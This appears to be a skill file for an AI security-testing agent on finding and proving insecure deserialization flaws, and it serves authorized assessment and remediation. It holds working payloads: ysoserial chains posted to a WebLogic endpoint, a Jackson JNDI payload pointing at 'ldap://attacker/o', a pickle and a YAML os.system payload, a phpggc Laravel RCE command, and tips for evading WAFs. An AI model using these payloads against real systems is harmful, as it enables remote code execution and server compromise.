---
name: insecure-deserialization
description: Probing deserialization weaknesses in Java, Python, PHP, .NET, Ruby, and Node.js — gadget chains, type confusion, and how to prove impact without collateral damage
triggers: "pickle, objectinputstream, deserializ, rmi registry, java.serialization"
---

# Insecure Deserialization

When an application unmarshals attacker-influenced bytes or structured blobs, magic methods and gadget chains take over. The result can be remote code execution, authentication bypass, or silent logic changes. Any endpoint that accepts serialized objects, session blobs, or opaque binary tokens is therefore in scope.

## Attack Surface

**Formats**
- Java: native Java serialization, XStream, object-bound JSON (Jackson, Fastjson), YAML (SnakeYAML), Hessian/Burlap, Kryo
- Python: `pickle`, unsafe `yaml.load`, `marshal`, shelve
- PHP: `unserialize()`, Phar deserialization
- .NET: `BinaryFormatter`, `Json.NET TypeNameHandling`, ViewState
- Ruby: `Marshal.load`, YAML.load
- Node.js: `node-serialize`, `unserialize.js` (less common; merge bugs belong in prototype_pollution)

**Transports and Containers**
- Any of these formats can arrive over Java RMI/JMX, HTTP and RPC endpoints, messaging protocols, queues, signed wrappers, and vendor-specific binary envelopes

**Input Locations**
- Session cookies and tokens; hidden form fields
- API parameters (`data`, `state`, `object`, base64 blobs)
- Message queues, WebSocket binary frames, uploaded files
- Cache entries and database columns storing serialized objects

## Reconnaissance

**Detection Signals**
- Base64 blobs whose decoded head starts with magic bytes:
  - Java: `ac ed 00 05` (hex `rO0` base64)
  - PHP: `O:`, `a:`, `s:` prefixes after decode
  - Python pickle: `\x80\x04` (protocol 4) / `\x80\x02` after decode
  - .NET BinaryFormatter: starts with `00 01 00 00 00 ff ff ff ff`
- A `Content-Type` naming binary or custom serialization (`application/x-java-serialized-object`)
- Frameworks that reveal it: Spring, Struts, or JSF behind Java (a JSF target means loading `jsf` for the ViewState decode ladder); Symfony sessions in PHP
- Paths that front a deserializer: `/remoting/`, `/invoker/`, `/jmx-console/`, `/wls-wsat/`

**Deserializer sinks to recognize** (stack traces, leaked source, decompiled apps)
```
pickle.loads    unserialize(    ObjectInputStream    BinaryFormatter
yaml.load       readObject(     TypeNameHandling    Marshal.load
```

## Key Vulnerabilities

### Java Deserialization

**Gadget Chains**
- Commons Collections, Commons BeanUtils, Spring, Groovy, Rome, and JDK-only chains; what exists depends on the classpath
- Use ysoserial in authorized testing, or assemble the chain yourself against the classpath in front of you

**Test Flow**
1. Identify the sink: HTTP parameter, cookie, RMI, or exposed JMX
2. Fingerprint library versions from errors, headers, and bundled libraries
3. Build a payload for a chain that actually exists on that classpath, then watch for a DNS/HTTP callback or command execution

```bash
# Confirm the sink cheaply: a DNS/HTTP callback gadget shows deserialization is live, no commands needed
java -jar ysoserial-all.jar CommonsCollections6 'curl http://OAST_HOST/deser' | base64 -w0
# Ship it as the body (or a cookie) to the sink you identified
curl http://target/wls-wsat/CoordinatorPortType \
  -H "Content-Type: application/x-java-serialized-object" \
  --data-binary @payload.b64
```

**Apache Shiro rememberMe**
- Login responses set `Set-Cookie: rememberMe=`, which holds AES-encrypted Java serialization
- Publicly known default or shipped AES keys (version-dependent) allow decrypt-then-deserialize. Rebuild the cookie with ysoserial and the recovered key, and pre-auth RCE follows. Fingerprint the Shiro version first; releases have rotated those keys

**Jackson / JSON Typing**
```json
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o", "autoCommit":true}]
```
This requires `enableDefaultTyping` or `@JsonTypeInfo` so the attacker can choose the type.

**JNDI Pivots Reached Through Object Construction**

JNDI injection is not a serialization format. It enters this workflow when an attacker-chosen type, setter, or gadget invokes `Context.lookup()` during construction or property population. `JdbcRowSetImpl` and some older polymorphic JSON chains are examples. Log4j reaches JNDI through a different input path and does not belong here.

- Follow `dataSourceName`, `jndiName`, and `namingURL` down to the exact lookup API and provider.
- Note which schemes and provider factories exist (`ldap`, `ldaps`, `rmi`, DNS URL context, or application-specific naming providers). Do not treat `dns://` as a universal oracle; it fires only when a DNS provider and that lookup path are present.
- Keep five capabilities separate: the network lookup, processing of remote objects or references, serialized LDAP attributes, remote codebase loading, and local object-factory invocation. Each has its own runtime controls.
- JEP 290 filters incoming Java serialization graphs; it does not affect JNDI remote codebase loading. Later JDK updates added provider-specific controls for remote class loading and serialized data, and current JDKs refuse remote classes unless configured otherwise. Record the exact JDK build and provider properties instead of assuming a single "modern Java" rule.
- When remote class loading is unavailable, check whether the returned reference still reaches a compatible **local** `ObjectFactory`, a bean-property path, an expression engine, a script engine, or an already-loaded class. Verify exact class names, versions, module access, and trigger methods against the deployed classpath.

**Hessian / Burlap**
- `HessianInput`/`Hessian2Input` decode these binary RPC formats. Even though this is not native Java serialization, attacker-supplied object graphs still reach gadgets.
- Treat serializer version, allowed type metadata, invoked constructors and setters, collection and comparator behavior, and the classpath as independent prerequisites.
- Use `semantic_confusion` where a proxy or routing policy is believed to keep the RPC endpoint out of reach.
- Read the deployed libraries rather than trusting generic gadget labels. Similarly named Spring, Resin, Tomcat, XBean, EL, or Groovy classes are not interchangeable.

### Python Pickle

Pickle's `__reduce__` executes arbitrary code during unpickling by design:
```python
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
# base64-encode pickle.dumps(Exploit()), then deliver it as a cookie/param
```

**YAML**
```yaml
!!python/object/apply:os.system ['id']
```
Wherever `yaml.load` replaces `yaml.safe_load`, this is reachable.

### PHP unserialize()

**Object Injection**
- Follow these magic methods: `__wakeup`, `__destruct`, `__toString`, `__call`
- POP chains through framework classes (Laravel, Symfony, WordPress plugins)

**Phar Deserialization**
- Upload or reference a `phar://` wrapper so a file operation deserializes the metadata it carries

### .NET Deserialization

**BinaryFormatter / LosFormatter**
- Neither is safe with untrusted input; published gadget chains yield full RCE (ysoserial.net)

**Json.NET**
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework", ...}
```
Present whenever `TypeNameHandling` is anything other than `None`.

**ViewState**
- A StateFormatter with the MAC disabled, or with weak machine keys, allows forged view state that is then deserialized

### Ruby Marshal

- Passing user input to `Marshal.load` exposes gadget chains in Rails/Devise versions (context-dependent)

## Advanced Techniques

**Signed Blob Bypass**
- A weak HMAC secret, or an algorithm you can confuse, lets you forge the serialized payload
- Strip the signature and retry on paths that never validate it
- Length-extend the MAC where older custom schemes allow it

**Second-Order Deserialization**
- Store the serialized blob in a profile or import, then let an admin export, a cache warm-up, or a batch job consume it

**Compression Wrappers**
- Put gzip behind base64 so a WAF that inspects only the surface passes it through

## Testing Methodology

1. **Locate sinks**: decode/unmarshal calls that user-influenced data can reach
2. **Identify the format**: magic bytes, error stack traces, and framework fingerprints
3. **Get a safe oracle first**: a DNS/HTTP OAST callback or a sleep/ping, before attempting full RCE
4. **Pick a realistic gadget**: check the classpath and runtime version against chains known to exist
5. **Smallest possible PoC**: prove execution or the logic bypass with the least destructive command
6. **Session stores early**: prioritize server-side session handling (Java, PHP)

## Validation

1. Show that an attacker-controlled object graph reaches a dangerous sink (unmarshal, readObject)
2. Show the consequence: RCE with a bounded command, an auth-bypass object, or a rewired privilege field
3. Provide the encoded payload and the exact injection point (cookie name, parameter, header)
4. Replay against a patched version or a second instance and confirm harmless failure
5. Record the library, version, and gadget chain class names so remediation has something concrete to fix

## False Positives

- Base64 content that is encrypted or HMAC-signed, with verification before deserialization
- Deserialization restricted to primitives (whitelisted schema, no polymorphic types)
- No `pickle`/`Marshal` anywhere; JSON becomes a plain dict without instantiating objects
- The deserializer runs in a sandbox cut off from network and exec primitives (confirm this thoroughly before believing it)
- A stack trace names a serialization class while no input path ever unmarshals (dead code)

## Bypass Methods

- Layer the encodings: base64, then gzip, then the serialized form
- Target alternative parameters that persist the same session (`session`, `session_backup`, `state`)
- Change the content type, or move the parameter (GET, POST, cookie)
- Type confusion: send a JSON array where an object is expected and a different deserializer branch opens
- Unicode or UTF-7 smuggling inside PHP serialized strings (legacy contexts)

## Impact

- Code execution on the application server
- Authentication bypass from forged session objects
- Privilege escalation through role or admin fields inside deserialized classes
- Total compromise of any Java/PHP/.NET stack carrying a known gadget library

## Pro Tips

1. Fingerprint versions first; blind ysoserial runs waste time and make noise
2. On production-like targets, lead with DNS/HTTP callback gadgets and defer command execution
3. Look past the obvious cookie names: `JSESSIONID` alternatives, `.ASPXAUTH`, `laravel_session`, and custom tokens all matter
4. Where the request/response reveals the format, trace which inputs reach the deserializer
5. Legacy ASP.NET still ships ViewState with the MAC disabled; probe `.aspx` apps early
6. Treat JNDI lookup, reference and object processing, remote codebase loading, and local factory invocation as four separate stages
7. A locked-down enterprise deserialization endpoint may still be reachable past a proxy or through path-normalization mismatch; pair `semantic_confusion`

## Tooling

Most effort here goes into payload generation. The sandbox already has `git`/`python`/`go` and **interactsh-client** (OAST); add a JRE or `php-cli` for the Java or PHP generators.

| Tool | Language / format | Purpose |
|------|-------------------|-----|
| **ysoserial** (frohoff) | Java native | `CommonsCollections1-7`, `Groovy1`, `Spring1/2` gadget payloads, plus `URLDNS` for a DNS oracle that runs nothing on the target. A JRE is required. |
| **phpggc** (ambionics) | PHP `unserialize` / Phar | POP chains for Laravel, Symfony, WordPress, Drupal, and Monolog. Needs `php-cli` present. |
| **ysoserial.net** | .NET `BinaryFormatter` / Json.NET | Windows and .NET gadget payloads. Needs .NET/mono, so generally unavailable inside a Linux sandbox. |
| **marshalsec** | Java Hessian/Burlap, Kryo, JSON, and JNDI reference tooling | Reserved for cases where a non-native Java marshaller forces it, built only from a reviewed, pinned upstream commit. There is no stable release, and it deliberately bundles historical gadget dependencies — never treat it as a globally installed default. |

```
# Java: prove the sink without execution — a DNS oracle goes first, ahead of any RCE chain
java -jar ysoserial.jar URLDNS "http://$(interactsh-client -json | jq -r .host)" | base64 -w0

# PHP: Laravel POP chain as base64 — quickest route through a framework gadget
./phpggc -b Laravel/RCE9 system id
```

Prove the sink with a callback (`URLDNS` or an interactsh OAST hit) before firing a command-exec chain. Match the chain to the fingerprinted library version; a mismatch produces noise and little else.

## Summary

Treat untrusted deserialization as critical until proven otherwise. Safety comes from schema-validated JSON with no type polymorphism, `yaml.safe_load`, encrypted and signed tokens, or dropping custom serialization entirely. Prove impact with a callback or bounded execution; an error stack trace alone proves nothing.
